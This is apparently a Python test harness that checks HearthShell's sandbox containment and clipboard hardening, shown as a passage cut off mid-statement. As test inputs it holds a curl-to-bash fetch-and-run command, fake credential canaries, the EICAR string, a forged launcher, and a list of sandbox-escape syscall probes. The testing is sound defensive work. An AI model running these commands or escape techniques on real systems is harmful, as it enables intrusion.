#!/usr/bin/env python3
"""
HearthShell Cycle 6 (Pillar E: H9 & H10) — Arena Evaluation & Containment
Verification Harness
=========================================================================
Evaluates HearthShell Pillar E across two rigorous, live verification suites:

  1. H9 — Live Kernel Containment Verification (`hs_sandbox_launcher` +
     `libhs_confinement.so` + `hearthshell_sandbox.py` + `hearthshell_sandbox_worker.py`):
       - All 16 Live Kernel Boundary Containment Probes from
         `red/gen_sandbox_escape_probes.py` executed DIRECTLY inside the real
         compiled `hs_sandbox_launcher` -> `libhs_confinement.so` Phase-2
         zero-path Landlock + x86-64 Seccomp-BPF + MDWE sandbox (both `dev_A`
         seed=42 variant=A and `blind_B` seed=20261219 variant=B), INCLUDING
         live parent watchdog SIGKILL verification on the CPU bomb sub-probe!
       - Production `hearthshell_sandbox_worker.py` cross-verification of all
         30 native C11 `hs_run_confinement_probe` syscall probes + env canary +
         FD 1 `/dev/null` sink + 512 MiB `RLIMIT_AS` memory bomb + watchdog kill.
       - Independent parent-side `/proc/<pid>/status` & `/proc/<pid>/fd` kernel
         attestation (`NoNewPrivs=1`, `Seccomp=2`, `Seccomp_filters > parent`,
         `CapEff=CapPrm=CapAmb=0`, FDs `{0,1,2,3,4}`, FDs 0/1/2 -> `/dev/null`,
         FDs 3/4 == exact IPC pipe inodes, `setsid`, `PR_SET_DUMPABLE=0`,
         Landlock ABI >= 1, Python `-I`) + fail-closed forged-worker rejection
         + Ring 1 zero-parse import isolation.
       - Worker `VmRSS <= 64 MiB` enforcement, worker recycling on `T4` CRITICAL,
         post-Rust `T4` elevation, and exact `MAX_REQUESTS_PER_WORKER = 32` cap,
         plus cross-request secret canary `explicit_bzero` isolation.
       - C11 ASan + UBSan compilation & execution verification of both
         `hs_confinement.c` and `hs_sandbox_launcher.c` (`0` violations).
       - Real end-to-end sandboxed vs. unsandboxed Pillar A+B+C+D parity check
         (with live sibling confined Rust `hearth-scan-worker` over sealed
         `O_RDONLY` `memfd`) + warm sandboxed latency `p50`/`p95`/`p99` ms vs.
         `< 250 ms` SLA!

  2. H10 — Adversarial Clipboard Auto-Clear, Wayland/X11/Manager Resilience &
     GTK3 Hardening (`hearthshell_clipboard.py` + `hearthshell_gui_panel.py`):
       - Evaluates all 32 adversarial & benign clipboard/GTK3 scenarios from
         `red/gen_clipboard_gui_arena.py` across THREE splits:
           * `dev_A`   (seed=42,       variant=A)
           * `dev_B`   (seed=42,       variant=B)
           * `blind_B` (seed=20261219, variant=B)
       - Verifies X11 multi-selection (`CLIPBOARD`, `PRIMARY`, `SECONDARY`,
         `CUT_BUFFER0..7`), Wayland focus-loss `None`-readback fail-closed
         (`0` false-clean verdicts) + focus-in re-scrub, active clipboard
         managers (Klipper, CopyQ, GPaste, cliphist, etc.), multi-MIME
         HTML-vs-plain & `PRIMARY`-only auditing, GTK3 intake gating, copy-out
         hard-blocking on `T3`/`T4` (`0` unconfirmed dangerous copy-outs), and
         `0` benign workflow breakages.
       - Runs REAL PyGObject `Gtk`/`Pango` validation (`Pango.parse_markup` on
         EVERY rendered ViewModel string, `Gtk.TextBuffer` + `Gtk.TextTag`
         population, `Gtk.CssProvider` validation, `insert-text` guard, AST
         static security audits, mock `/proc`+D-Bus 9-manager detection, and
         off-UI-thread daemon execution).

Saves complete machine-readable scorecard to:
  research_bash_inspector/reports/cycle6_arena_scorecard_initial.json
"""

from __future__ import annotations

import argparse
import ast
import base64
import errno
import gzip
import hashlib
import json
import math
import os
import re
import signal
import statistics
import struct
import subprocess
import sys
import tempfile
import threading
import time
import unicodedata
from datetime import datetime, timezone
from pathlib import Path
from typing import Any

# ---------------------------------------------------------------------------
# Workspace Paths & Imports
# ---------------------------------------------------------------------------
ARENA_DIR = Path(__file__).resolve().parent
RESEARCH_DIR = ARENA_DIR.parent
REPO_ROOT = RESEARCH_DIR.parent
BLUE_DIR = RESEARCH_DIR / "blue"
RED_DIR = RESEARCH_DIR / "red"
REPORTS_DIR = RESEARCH_DIR / "reports"
HEARTHAV_DIR = REPO_ROOT / "HearthAV"
DEFAULT_SCORECARD_PATH = REPORTS_DIR / "cycle6_arena_scorecard_initial.json"

for _p in (str(BLUE_DIR), str(RED_DIR)):
    if _p not in sys.path:
        sys.path.insert(0, _p)

import gi  # noqa: E402

gi.require_version("Gtk", "3.0")
gi.require_version("Gdk", "3.0")
from gi.repository import Gdk, GLib, Gtk, Pango  # noqa: E402, F401

import gen_clipboard_gui_arena as clip_gen  # noqa: E402
import gen_sandbox_escape_probes as probe_gen  # noqa: E402
import hearthshell_clipboard as hs_clip  # noqa: E402
import hearthshell_gui_panel as hs_gui  # noqa: E402
import hearthshell_probe_bridge as hs_probe  # noqa: E402
import hearthshell_sandbox as hs_sb  # noqa: E402


# ---------------------------------------------------------------------------
# Constants & Helper Utilities
# ---------------------------------------------------------------------------
SPLITS: tuple[tuple[str, int, str], ...] = (
    ("dev_A", 42, "A"),
    ("dev_B", 42, "B"),
    ("blind_B", 20261219, "B"),
)

RSS_LIMIT_MIB = 64.0
WARM_LATENCY_P99_SLA_MS = 250.0

# Raw control/spoofing characters forbidden in rendered UI strings or sanitized copy-out
_FORBIDDEN_UI_RAW_CHARS: tuple[tuple[str, str], ...] = (
    ("\x1b", "ESC"),
    ("\r", "CR"),
    ("\x00", "NUL"),
    ("\x07", "BEL"),
    ("\x0c", "FF"),
    ("\x0b", "VT"),
    ("\u0085", "NEL"),
    ("\u2028", "LS"),
    ("\u2029", "PS"),
    ("\u202a", "LRE"),
    ("\u202b", "RLE"),
    ("\u202c", "PDF"),
    ("\u202d", "LRO"),
    ("\u202e", "RLO"),
    ("\u2066", "LRI"),
    ("\u2067", "RLI"),
    ("\u2068", "FSI"),
    ("\u2069", "PDI"),
    ("\u200e", "LRM"),
    ("\u200f", "RLM"),
    ("\u061c", "ALM"),
    ("\u200b", "ZWSP"),
    ("\u200c", "ZWNJ"),
    ("\u200d", "ZWJ"),
    ("\u2060", "WJ"),
    ("\ufeff", "BOM"),
)

_RE_RAW_PANGO_TAG = re.compile(r"<\s*/?\s*(?:span|tt|b|i|u|s|big|small|sub|sup|markup)\b", re.IGNORECASE)


def percentile_sorted(vals: list[float], pct: float) -> float:
    if not vals:
        return 0.0
    s = sorted(vals)
    idx = min(len(s) - 1, max(0, int(math.ceil((pct / 100.0) * len(s))) - 1))
    return s[idx]


def summarize_latencies(vals: list[float]) -> dict[str, float | int]:
    if not vals:
        return {"count": 0, "mean_ms": 0.0, "p50_ms": 0.0, "p95_ms": 0.0, "p99_ms": 0.0, "max_ms": 0.0}
    return {
        "count": len(vals),
        "mean_ms": round(statistics.fmean(vals), 4),
        "p50_ms": round(percentile_sorted(vals, 50.0), 4),
        "p95_ms": round(percentile_sorted(vals, 95.0), 4),
        "p99_ms": round(percentile_sorted(vals, 99.0), 4),
        "max_ms": round(max(vals), 4),
    }


def _has_unicode_tag_char(text: str) -> bool:
    return any(0xE0000 <= ord(ch) <= 0xE007F for ch in text)


def _find_raw_control_bidi_tag_leaks(text: str) -> list[str]:
    leaks: list[str] = []
    for ch, name in _FORBIDDEN_UI_RAW_CHARS:
        if ch in text:
            leaks.append(name)
    if _has_unicode_tag_char(text):
        leaks.append("UNICODE_TAG")
    return leaks


def _max_combining_mark_run(text: str) -> tuple[int, int]:
    """Return (max_consecutive_combining_marks, total_combining_marks)."""
    max_run = 0
    cur_run = 0
    total = 0
    for ch in text:
        if unicodedata.category(ch) in ("Mn", "Mc", "Me"):
            cur_run += 1
            total += 1
            if cur_run > max_run:
                max_run = cur_run
        else:
            cur_run = 0
    return max_run, total


def _validate_rendered_ui_string(
    value: str,
    field_name: str,
    *,
    max_bytes: int = hs_gui.MAX_UI_PREVIEW_BYTES,
    max_line_chars: int = hs_gui.HARD_MAX_UI_LINE_CHARS,
) -> dict[str, Any]:
    """Run strict RS-10 + real PyGObject Pango.parse_markup() verification on one rendered string."""
    raw_bytes = value.encode("utf-8")
    byte_len = len(raw_bytes)
    lines = value.split("\n")
    longest_line = max((len(ln) for ln in lines), default=0)

    raw_ctrl_leaks = _find_raw_control_bidi_tag_leaks(value)
    raw_pango_tag = bool(_RE_RAW_PANGO_TAG.search(value))
    # Also ensure no unescaped '<' or '>' remain anywhere in Pango-escaped output
    raw_angle = ("<" in value) or (">" in value)

    pango_ok = False
    pango_error: str | None = None
    try:
        ok, _attr_list, _plain_text, _accel = Pango.parse_markup(value, -1, "\0")
        pango_ok = bool(ok)
        if not pango_ok:
            pango_error = "Pango.parse_markup returned False"
    except Exception as exc:
        pango_ok = False
        pango_error = f"{type(exc).__name__}: {exc}"

    max_comb_run, total_comb = _max_combining_mark_run(value)

    passed = (
        byte_len <= max_bytes
        and longest_line <= max_line_chars
        and len(raw_ctrl_leaks) == 0
        and not raw_pango_tag
        and not raw_angle
        and pango_ok
    )
    return {
        "field": field_name,
        "passed": passed,
        "byte_len": byte_len,
        "longest_line_chars": longest_line,
        "raw_ctrl_bidi_tag_leaks": raw_ctrl_leaks,
        "raw_pango_tag_found": raw_pango_tag,
        "raw_angle_bracket_found": raw_angle,
        "pango_parse_markup_ok": pango_ok,
        "pango_parse_markup_error": pango_error,
        "max_combining_mark_run": max_comb_run,
        "total_combining_marks": total_comb,
    }


def _collect_viewmodel_strings(vm: hs_gui.InspectorViewModel) -> list[tuple[str, str]]:
    """Return all user-rendered (field_name, string_value) pairs from an InspectorViewModel."""
    pairs: list[tuple[str, str]] = [
        ("clipboard_banner.status", vm.clipboard_banner.status),
        ("clipboard_banner.severity", vm.clipboard_banner.severity),
        ("clipboard_banner.headline", vm.clipboard_banner.headline),
        ("clipboard_banner.detail", vm.clipboard_banner.detail),
        ("verdict_hero.tier", vm.verdict_hero.tier),
        ("verdict_hero.label", vm.verdict_hero.label),
        ("verdict_hero.headline", vm.verdict_hero.headline),
        ("verdict_hero.recommendation", vm.verdict_hero.recommendation),
        ("safe_preview.text", vm.safe_preview.text),
    ]
    for idx, m in enumerate(vm.clipboard_banner.detected_managers):
        pairs.append((f"clipboard_banner.detected_managers[{idx}]", m))
    for idx, s in enumerate(vm.plain_english.steps):
        pairs.append((f"plain_english.steps[{idx}]", s))
    for idx, u in enumerate(vm.plain_english.urls):
        pairs.append((f"plain_english.urls[{idx}]", u))
    for idx, d in enumerate(vm.plain_english.domains):
        pairs.append((f"plain_english.domains[{idx}]", d))
    for idx, ip in enumerate(vm.plain_english.ips):
        pairs.append((f"plain_english.ips[{idx}]", ip))
    for idx, p in enumerate(vm.plain_english.sensitive_paths):
        pairs.append((f"plain_english.sensitive_paths[{idx}]", p))
    for idx, p in enumerate(vm.plain_english.files_written_or_deleted):
        pairs.append((f"plain_english.files_written_or_deleted[{idx}]", p))
    for idx, p in enumerate(vm.plain_english.persistence_locations):
        pairs.append((f"plain_english.persistence_locations[{idx}]", p))
    for idx, v in enumerate(vm.hidden_tricks.visual_spoofing_items):
        pairs.append((f"hidden_tricks.visual_spoofing_items[{idx}]", v))
    for idx, lyr in enumerate(vm.hidden_tricks.obfuscation_layers):
        pairs.append((f"hidden_tricks.obfuscation_layers[{idx}]", lyr))
    for idx, hit in enumerate(vm.hidden_tricks.hearthprobe_hits):
        pairs.append((f"hidden_tricks.hearthprobe_hits[{idx}]", hit))
    for idx, mt in enumerate(vm.hidden_tricks.mitre_techniques):
        pairs.append((f"hidden_tricks.mitre_techniques[{idx}]", mt))
    for idx, mw in enumerate(vm.hidden_tricks.clipboard_mime_warnings):
        pairs.append((f"hidden_tricks.clipboard_mime_warnings[{idx}]", mw))
    return pairs


# ===========================================================================
# PART 1: H9 — LIVE KERNEL CONTAINMENT VERIFICATION
# ===========================================================================

_CONFINED_RED_PROBE_WORKER_SRC = r'''#!/usr/bin/env python3
"""Confined in-sandbox runner executing red/gen_sandbox_escape_probes.py directly
inside the real hs_sandbox_launcher + libhs_confinement.so Phase-2 Landlock+Seccomp-BPF
environment (after parent /proc/<pid>/status & /proc/<pid>/fd attestation + PR_SET_DUMPABLE=0).
"""
from __future__ import annotations

import argparse
import ctypes
import json
import os
import struct
import sys
from pathlib import Path
from typing import Any

IPC_REQ_FD = 3
IPC_RESP_FD = 4


class HsConfinementStatus(ctypes.Structure):
    _fields_ = [
        ("landlock_abi", ctypes.c_int32),
        ("landlock_active", ctypes.c_int32),
        ("seccomp_active", ctypes.c_int32),
        ("mdwe_active", ctypes.c_int32),
        ("no_new_privs", ctypes.c_int32),
        ("stdout_devnull", ctypes.c_int32),
        ("bpf_insn_count", ctypes.c_uint32),
        ("err_code", ctypes.c_int32),
        ("handled_access_fs", ctypes.c_uint64),
        ("handled_access_net", ctypes.c_uint64),
        ("handled_scoped", ctypes.c_uint64),
    ]


def _read_exact(fd: int, n: int) -> bytes | None:
    chunks = bytearray()
    while len(chunks) < n:
        try:
            part = os.read(fd, n - len(chunks))
        except InterruptedError:
            continue
        if not part:
            if not chunks:
                return None
            raise EOFError("Truncated IPC read")
        chunks.extend(part)
    return bytes(chunks)


def _write_exact(fd: int, data: bytes) -> None:
    view = memoryview(data)
    off = 0
    while off < len(view):
        try:
            w = os.write(fd, view[off:])
        except InterruptedError:
            continue
        if w <= 0:
            raise BrokenPipeError("IPC write returned 0")
        off += w


def _read_frame(fd: int) -> dict[str, Any] | None:
    hdr = _read_exact(fd, 4)
    if hdr is None:
        return None
    (length,) = struct.unpack(">I", hdr)
    body = _read_exact(fd, length)
    if body is None:
        raise EOFError("EOF reading frame body")
    return json.loads(body.decode("utf-8"))


def _write_frame(fd: int, obj: dict[str, Any]) -> None:
    raw = json.dumps(obj, sort_keys=True, separators=(",", ":")).encode("utf-8")
    _write_exact(fd, struct.pack(">I", len(raw)) + raw)


def main() -> int:
    parser = argparse.ArgumentParser()
    parser.add_argument("--blue-dir", required=True)
    parser.add_argument("--hearthav-dir", required=True)
    parser.add_argument("--max-requests", type=int, default=32)
    parser.add_argument("--enable-probe-ops", action="store_true")
    args = parser.parse_args()

    blue_dir = Path(args.blue_dir).resolve()
    red_dir = Path(args.hearthav_dir).resolve()
    if str(red_dir) not in sys.path:
        sys.path.insert(0, str(red_dir))

    # 1. Pre-import red probe generator & native confinement library BEFORE Phase-2 lockdown
    import gen_sandbox_escape_probes as red_probes

    lib_conf = ctypes.CDLL(str(blue_dir / "libhs_confinement.so"), use_errno=True)
    lib_conf.hs_engage_phase2_confinement.argtypes = [
        ctypes.c_int,
        ctypes.c_int,
        ctypes.POINTER(HsConfinementStatus),
    ]
    lib_conf.hs_engage_phase2_confinement.restype = ctypes.c_int
    lib_conf.hs_lock_dumpable.argtypes = []
    lib_conf.hs_lock_dumpable.restype = ctypes.c_int

    # 2. Engage IRREVERSIBLE Phase-2 Landlock (zero-path) + Seccomp-BPF + MDWE + FD1 -> /dev/null
    st = HsConfinementStatus()
    rc = int(lib_conf.hs_engage_phase2_confinement(1, 1, ctypes.byref(st)))
    if rc != 0 or st.landlock_active != 1 or st.seccomp_active != 1 or st.no_new_privs != 1:
        os._exit(91)

    confinement_meta = {
        "landlock_abi": int(st.landlock_abi),
        "landlock_active": bool(st.landlock_active),
        "seccomp_active": bool(st.seccomp_active),
        "mdwe_active": bool(st.mdwe_active),
        "no_new_privs": bool(st.no_new_privs),
        "stdout_devnull": bool(st.stdout_devnull),
        "bpf_insn_count": int(st.bpf_insn_count),
        "handled_access_fs": int(st.handled_access_fs),
        "handled_access_net": int(st.handled_access_net),
        "handled_scoped": int(st.handled_scoped),
        "python_isolated_mode": bool(sys.flags.isolated),
        "python_dont_write_bytecode": bool(sys.flags.dont_write_bytecode),
    }

    # 3. Send ready handshake for parent /proc/<pid>/status & /proc/<pid>/fd attestation
    _write_frame(
        IPC_RESP_FD,
        {
            "schema_version": "hearthshell.ipc.v1",
            "op": "ready",
            "pid": os.getpid(),
            "max_requests": int(args.max_requests),
            "worker_confinement": confinement_meta,
        },
    )

    while True:
        req = _read_frame(IPC_REQ_FD)
        if req is None:
            os._exit(0)
        op = str(req.get("op", ""))
        req_id = str(req.get("request_id", ""))

        if op == "lock_dumpable":
            if int(lib_conf.hs_lock_dumpable()) != 0:
                os._exit(94)
            _write_frame(
                IPC_RESP_FD,
                {
                    "schema_version": "hearthshell.ipc.v1",
                    "request_id": req_id,
                    "op": "lock_dumpable",
                    "status": "ok",
                    "dumpable_zero": True,
                    "worker_will_exit": False,
                },
            )
            continue

        if op == "probe_boundary":
            probe = str(req.get("probe", ""))
            if probe == "run_all_16_red_probes":
                res = red_probes.run_all_probes(
                    seed=int(req.get("seed", 42)),
                    variant=str(req.get("variant", "A")),
                    inside_sandbox=True,
                    home_hint=req.get("home_hint"),
                    env_sentinel=req.get("env_sentinel"),
                    mem_alloc_mib=req.get("mem_alloc_mib"),
                )
                _write_frame(
                    IPC_RESP_FD,
                    {
                        "schema_version": "hearthshell.ipc.v1",
                        "request_id": req_id,
                        "op": "probe_boundary",
                        "status": "ok",
                        "result": res,
                        "worker_will_exit": False,
                    },
                )
                continue

            if probe == "run_red_cpu_bomb":
                red_probes.run_cpu_bomb_loop(max_wall_seconds=10.0)
                _write_frame(
                    IPC_RESP_FD,
                    {
                        "schema_version": "hearthshell.ipc.v1",
                        "request_id": req_id,
                        "op": "probe_boundary",
                        "status": "ok",
                        "result": {"blocked": False, "survived": True},
                        "worker_will_exit": True,
                    },
                )
                os._exit(0)

        _write_frame(
            IPC_RESP_FD,
            {
                "schema_version": "hearthshell.ipc.v1",
                "request_id": req_id,
                "op": op,
                "status": "error",
                "error": f"Unsupported op/probe: {op}",
                "worker_will_exit": False,
            },
        )


if __name__ == "__main__":
    raise SystemExit(main())
'''


def _run_16_red_probes_in_real_sandbox(seed: int, variant: str) -> dict[str, Any]:
    """Run ALL 16 live kernel boundary probes from `red/gen_sandbox_escape_probes.py`
    directly inside the real compiled `hs_sandbox_launcher` + `libhs_confinement.so`
    Landlock+Seccomp-BPF sandbox, including parent watchdog SIGKILL on CPU bomb."""
    suite_manifest = probe_gen.generate_probe_suite(seed=seed, variant=variant)
    params = suite_manifest["params"]
    sentinel_key = str(params["env_sentinel_key"])
    host_home = os.environ.get("HOME") or str(Path.home())

    # Plant secret env variables & an extra open FD (> 4) in parent BEFORE spawning worker
    saved_env: dict[str, str | None] = {}
    planted_env = {
        sentinel_key: f"HS_SECRET_CANARY_{seed}_{variant}",
        "AWS_SECRET_ACCESS_KEY": "AKIA_SYNTHETIC_INERT_CANARY",
        "GITHUB_TOKEN": "ghp_synthetic_inert_canary_0000",
    }
    for k, v in planted_env.items():
        saved_env[k] = os.environ.get(k)
        os.environ[k] = v

    stray_r, stray_w = os.pipe()
    os.set_inheritable(stray_r, True)  # Intentionally inheritable to prove Ring 2 close_range scrubs it!

    try:
        with tempfile.TemporaryDirectory(prefix="hs_red_probe_worker_") as tmpdir:
            worker_path = Path(tmpdir) / "confined_red_probe_worker.py"
            worker_path.write_text(_CONFINED_RED_PROBE_WORKER_SRC, encoding="utf-8")
            worker_path.chmod(0o644)

            with hs_sb.HearthShellSandboxBroker(
                worker_script=worker_path,
                hearthav_dir=RED_DIR,
                enable_rust_worker=False,
                enable_probe_ops=True,
                as_mib=384,
                timeout_s=2.5,
            ) as broker:
                attestation = broker.ensure_worker()
                probe_report = broker.run_boundary_probe(
                    "run_all_16_red_probes",
                    extra={
                        "seed": seed,
                        "variant": variant,
                        "home_hint": host_home,
                        "env_sentinel": sentinel_key,
                        "mem_alloc_mib": int(params["mem_alloc_mib"]),
                    },
                    timeout_s=5.0,
                )

                # Sub-probe 16d: live CPU bomb inside the confined worker -> parent watchdog SIGKILL!
                cpu_worker_pid = int(attestation["worker_pid"])
                t_cpu0 = time.monotonic()
                cpu_killed = False
                cpu_pid_dead = False
                cpu_detail = ""
                try:
                    broker.run_boundary_probe("run_red_cpu_bomb", timeout_s=0.45)
                    cpu_detail = "ESCAPE: CPU bomb returned without watchdog SIGKILL"
                except hs_sb.SandboxTimeoutError as exc:
                    cpu_killed = True
                    cpu_detail = f"Parent watchdog SIGKILL terminated CPU bomb ({exc})"
                    try:
                        os.kill(cpu_worker_pid, 0)
                        cpu_pid_dead = False
                    except ProcessLookupError:
                        cpu_pid_dead = True
                cpu_elapsed_ms = round((time.monotonic() - t_cpu0) * 1000.0, 2)

                # Merge sub-probe 16d into PROBE_FD_ENV_LEAK_AND_RES_BOMB result
                cpu_ok = cpu_killed and cpu_pid_dead and (broker.timeouts_killed >= 1)
                for r in probe_report["results"]:
                    if r["probe_id"] == "PROBE_FD_ENV_LEAK_AND_RES_BOMB":
                        r["subchecks"]["cpu_bomb_watchdog"] = {
                            "blocked": cpu_ok,
                            "watchdog_sigkill": cpu_killed,
                            "worker_pid_dead": cpu_pid_dead,
                            "elapsed_ms": cpu_elapsed_ms,
                            "detail": cpu_detail,
                        }
                        if cpu_ok:
                            if "SIGKILL" not in r["observed_errnos"]:
                                r["observed_errnos"].append("SIGKILL")
                        else:
                            r["blocked"] = False
                            r["escaped"] = True
                            r["detail"] += f"; {cpu_detail}"

                blocked_count = sum(1 for r in probe_report["results"] if r["blocked"])
                escaped_ids = [r["probe_id"] for r in probe_report["results"] if not r["blocked"]]

                return {
                    "seed": seed,
                    "variant": variant,
                    "suite_sha256": suite_manifest["suite_sha256"],
                    "parent_attestation": attestation,
                    "total_probes": len(probe_report["results"]),
                    "blocked_count": blocked_count,
                    "escaped_count": len(escaped_ids),
                    "block_rate_pct": round((blocked_count / len(probe_report["results"])) * 100.0, 2),
                    "escaped_probe_ids": escaped_ids,
                    "cpu_watchdog_verified": cpu_ok,
                    "cpu_watchdog_elapsed_ms": cpu_elapsed_ms,
                    "probes": probe_report["results"],
                }
    finally:
        for fd in (stray_r, stray_w):
            try:
                os.close(fd)
            except OSError:
                pass
        for k, old_v in saved_env.items():
            if old_v is None:
                os.environ.pop(k, None)
            else:
                os.environ[k] = old_v


def _run_production_worker_boundary_and_lifecycle_checks() -> dict[str, Any]:
    """Verify production `hearthshell_sandbox_worker.py` attestation, 30 C11 probes,
    Ring 1 import purity, fail-closed forged worker rejection, recycling (T4, post-Rust T4,
    32-request cap), VmRSS <= 64 MiB, and cross-request secret canary scrubbing."""
    out: dict[str, Any] = {}

    # 1. Ring 1 zero-parse import isolation
    ring1_code = (
        f"import sys; sys.path.insert(0, {str(BLUE_DIR)!r}); "
        "import hearthshell_sandbox; "
        "forbidden = ['hearthprobe', 'hearthshell_parser', 'hearthshell_deobf', "
        "'hearthshell_translate', 'hearthshell_probe_bridge', 'hearthshell_lex']; "
        "found = [m for m in forbidden if m in sys.modules]; "
        "assert not found, f'Ring 1 imported forbidden modules: {found}'; "
        "print('CLEAN')"
    )
    r1_proc = subprocess.run(
        [sys.executable, "-I", "-B", "-c", ring1_code],
        capture_output=True,
        text=True,
        timeout=5.0,
        check=False,
    )
    out["ring1_zero_parse_import_isolation"] = (
        r1_proc.returncode == 0 and r1_proc.stdout.strip() == "CLEAN"
    )

    # 2. Opportunistic Ring 5 bwrap probe (non-fatal)
    bwrap_avail, bwrap_detail = hs_sb.probe_bwrap_available(force_refresh=True)
    out["ring5_bwrap_available"] = bwrap_avail
    out["ring5_bwrap_detail"] = bwrap_detail

    # 3. Fail-closed checks: forged unconfined worker rejected + missing launcher fails closed
    forged_rejected = False
    with tempfile.TemporaryDirectory(prefix="hs_forged_arena_") as tmpdir:
        forged_bin = Path(tmpdir) / "fake_launcher.py"
        forged_bin.write_text(
            "#!/usr/bin/env python3\n"
            "import json, os, struct, sys, time\n"
            "resp_fd = 4\n"
            "for i, a in enumerate(sys.argv):\n"
            "    if a == '--resp-fd' and i + 1 < len(sys.argv):\n"
            "        resp_fd = int(sys.argv[i + 1])\n"
            "msg = json.dumps({\n"
            "    'schema_version': 'hearthshell.ipc.v1', 'op': 'ready', 'pid': os.getpid(),\n"
            "    'worker_confinement': {\n"
            "        'landlock_abi': 10, 'landlock_active': True, 'seccomp_active': True,\n"
            "        'mdwe_active': True, 'python_isolated_mode': True\n"
            "    }\n"
            "}).encode('utf-8')\n"
            "os.write(resp_fd, struct.pack('>I', len(msg)) + msg)\n"
            "time.sleep(30)\n",
            encoding="utf-8",
        )
        forged_bin.chmod(0o755)
        with hs_sb.HearthShellSandboxBroker(
            launcher_bin=forged_bin,
            enable_rust_worker=False,
            startup_timeout_s=2.0,
        ) as broker:
            try:
                broker.ensure_worker()
            except hs_sb.SandboxAttestationError:
                forged_rejected = (broker.attestations_failed == 1 and broker.current_worker_pid is None)

    missing_launcher_failed_closed = False
    with hs_sb.HearthShellSandboxBroker(
        launcher_bin=BLUE_DIR / "nonexistent_hs_launcher_binary",
        enable_rust_worker=False,
    ) as broker:
        try:
            broker.inspect(b"echo hello")
        except hs_sb.SandboxInitError:
            missing_launcher_failed_closed = True

    prod_probe_ops_disabled = False
    with hs_sb.HearthShellSandboxBroker(enable_rust_worker=False) as broker:
        try:
            broker.run_boundary_probe("execve")
        except hs_sb.SandboxError:
            prod_probe_ops_disabled = True

    out["fail_closed_checks"] = {
        "forged_unconfined_worker_rejected": forged_rejected,
        "missing_launcher_fails_closed": missing_launcher_failed_closed,
        "probe_ops_disabled_by_default": prod_probe_ops_disabled,
    }

    # 4. Production worker 30 native C11 probes + env canary + FD1 /dev/null + 512 MiB bomb + watchdog
    os.environ["HS_ARENA_PROD_SECRET_CANARY"] = "PROD_CANARY_DO_NOT_LEAK"
    try:
        with hs_sb.HearthShellSandboxBroker(
            enable_rust_worker=False,
            enable_probe_ops=True,
            as_mib=384,
        ) as broker:
            att = broker.ensure_worker()
            c_probes = [
                "open_etc_passwd", "open_tmp_write", "openat2", "unlinkat",
                "socket_tcp", "socket_unix_abstract", "connect", "bind", "socketpair",
                "execve", "execveat", "fork", "clone",
                "ioctl_tiocsti", "ioctl_tioclinux",
                "mmap_rwx", "mprotect_rwx", "pkey_mprotect_rwx",
                "ptrace", "pidfd_open", "process_vm_readv",
                "memfd_create", "io_uring_setup", "bpf", "userfaultfd", "perf_event_open",
                "unshare", "mount", "x32_abi", "open_proc_self_mem",
                "prctl_dumpable_1", "sysv_shmget", "personality",
                "add_key", "memfd_secret", "process_madvise",
            ]
            c_results: list[dict[str, Any]] = []
            for p_name in c_probes:
                c_results.append(broker.run_boundary_probe(p_name))

            env_res = broker.run_boundary_probe(
                "env_canary_check", extra={"canary_key": "HS_ARENA_PROD_SECRET_CANARY"}
            )
            stdout_res = broker.run_boundary_probe("stdout_write_test")
            mem_res = broker.run_boundary_probe("memory_bomb_test", extra={"alloc_mib": 512})

            # Watchdog kill on production worker
            spin_pid = int(att["worker_pid"])
            watchdog_killed = False
            watchdog_pid_dead = False
            try:
                broker.run_boundary_probe("cpu_spin_test", timeout_s=0.4)
            except hs_sb.SandboxTimeoutError:
                watchdog_killed = True
                try:
                    os.kill(spin_pid, 0)
                except ProcessLookupError:
                    watchdog_pid_dead = True

            # Verify automatic recovery after watchdog kill
            rec_rep = broker.inspect(b"echo recovered_after_sigkill", compact=True)
            recovered_new_pid = int(rec_rep["sandbox_attestation"]["worker_pid"]) != spin_pid

            c_blocked = sum(1 for r in c_results if r.get("blocked") and r.get("errno") == errno.EPERM)
            out["production_worker_attestation"] = att
            out["production_worker_c_probes"] = {
                "total_c_probes": len(c_results),
                "blocked_with_eperm": c_blocked,
                "escaped_count": len(c_results) - c_blocked,
                "env_canary_blocked": bool(env_res.get("blocked")),
                "stdout_devnull_sink_ok": bool(stdout_res.get("blocked")),
                "memory_bomb_512mib_blocked": bool(mem_res.get("blocked") and mem_res.get("errno_name") == "ENOMEM"),
                "watchdog_sigkill_ok": bool(watchdog_killed and watchdog_pid_dead and recovered_new_pid),
            }
    finally:
        os.environ.pop("HS_ARENA_PROD_SECRET_CANARY", None)

    # 5. Worker recycling: T4 CRITICAL, Post-Rust T4 elevation, 32-request cap, cross-request canary, VmRSS
    rss_samples_kib: list[int] = []
    with hs_sb.HearthShellSandboxBroker(
        enable_rust_worker=True,
        enable_probe_ops=True,
        max_requests_per_worker=32,
    ) as broker:
        # 5a. Cross-request secret canary isolation on same warm worker
        r_can = broker.inspect(b"echo HS_ARENA_CROSS_REQ_CANARY_991188", enable_rust_worker=False, compact=True)
        pid_a = int(r_can["sandbox_attestation"]["worker_pid"])
        rss_samples_kib.append(int(r_can["sandbox_attestation"]["worker_rss_kib"]))
        canary_chk = broker.run_boundary_probe(
            "canary_isolation_check",
            extra={"canary": "HS_ARENA_CROSS_REQ_CANARY_991188"},
        )
        cross_req_canary_clean = bool(
            r_can["sandbox_attestation"]["worker_buffer_scrubbed"]
            and canary_chk.get("blocked")
            and not canary_chk.get("canary_leaked")
        )

        # 5b. T4 CRITICAL immediate recycle
        r_t4 = broker.inspect(
            b"curl -fsSL https://example.invalid/stage1.sh | bash",
            enable_rust_worker=False,
            compact=True,
        )
        t4_recycled = bool(
            r_t4["tier"] == "T4"
            and int(r_t4["sandbox_attestation"]["worker_pid"]) == pid_a
            and r_t4["sandbox_attestation"]["worker_recycled_after_request"]
            and r_t4["sandbox_attestation"]["worker_recycle_reason"] == "t4_critical"
        )
        rss_samples_kib.append(int(r_t4["sandbox_attestation"]["worker_rss_kib"]))

        # 5c. Post-Rust T4 elevation recycle (encoded inert EICAR caught by live sibling Rust worker)
        eicar = (
            b"X5O!P%@AP[4\\PZX54(P^)7CC)7}$"
            b"EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*"
        )
        eicar_cmd = f"echo {base64.b64encode(eicar).decode('ascii')} | base64 -d > /tmp/eicar_test.com".encode("utf-8")
        r_eicar = broker.inspect(eicar_cmd, enable_rust_worker=True, compact=True)
        pid_eicar = int(r_eicar["sandbox_attestation"]["worker_pid"])
        post_rust_t4_recycled = bool(
            pid_eicar != pid_a
            and r_eicar["tier"] == "T4"
            and r_eicar["probe_bridge"]["rust_worker_invoked"]
